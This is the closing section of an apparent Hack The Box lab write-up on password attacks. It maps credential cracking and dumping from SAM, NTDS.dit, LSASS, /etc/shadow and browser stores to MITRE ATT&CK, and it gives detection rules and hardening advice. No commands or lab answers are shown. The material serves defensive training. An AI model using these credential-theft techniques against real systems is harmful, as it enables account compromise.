## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

- Principle of Least Privilege (PoLP): Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).

- Input Validation & Parameterization: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.

- Network Boundary Segmentation: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.

- Telemetry & Threat Detection: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |

| Primary Tactic | Enterprise Penetration Testing & Adversary Simulation |

| Mitre Techniques | T1110.002, T1003, T1555 |

| Common Weakness Enumerations | CWE-522, CWE-328 |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |

| T1110.002 | Brute Force: Password Cracking | Credential Access | Cracking hashes offline via wordlists and rules |

| T1003 | OS Credential Dumping | Credential Access | Dumping hashes from SAM, NTDS.dit, LSASS, and /etc/shadow |

| T1555 | Credentials from Password Stores | Credential Access | Extracting credentials from browser storage, Keepass, and DPAPI |

### Identified Common Weakness Enumerations (CWE)

- [CWE-522 : Insufficiently Protected Credentials](https://cwe.mitre.org/data/definitions/522.html)

- [CWE-328 : Use of Weak Hash](https://cwe.mitre.org/data/definitions/328.html)

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Windows Event ID 4663 / 4656: Monitor unauthorized access requests to `LSASS.exe` process handles.

- Deploy Microsoft Defender Credential Guard to isolate LSASS memory in a virtualized container.

- Enforce modern slow hashing algorithms (Argon2id, bcrypt, PBKDF2) for stored application credentials instead of fast hashes (MD5, SHA1).

## Authoritative References & Recommended Reading

- [HTB Academy: Password Attacks](https://academy.hackthebox.com/module/147) — Official Hack The Box curriculum track

- [John the Ripper Official Documentation](https://www.openwall.com/john/doc/) — Password cracker reference

- [SecLists Password Dictionaries](https://github.com/danielmiessler/SecLists/tree/master/Passwords) — Standard wordlist collections

- [NIST SP 800-63B Authentication Guidelines](https://pages.nist.gov/800-63-3/sp800-63b.html) — Modern password complexity and length requirements

 Fast Lab Solutions & Flags Summary Cheatsheet Component 

Exercise Summary

### Questions & Targets Summary

        Quick reference table of questions, target commands, and checkpoints covered in this module.
      

0 Questions

| Page / # | Lab Question | Flag / Answer | Walkthrough |

 Bottom Series Next/Previous Controls 

← Previous in series HTB Labs: Part 18 - SQLMap Essentials - Full Solutions
Next in series → HTB Labs: Part 20 - Server-side Attacks - Full Solutions
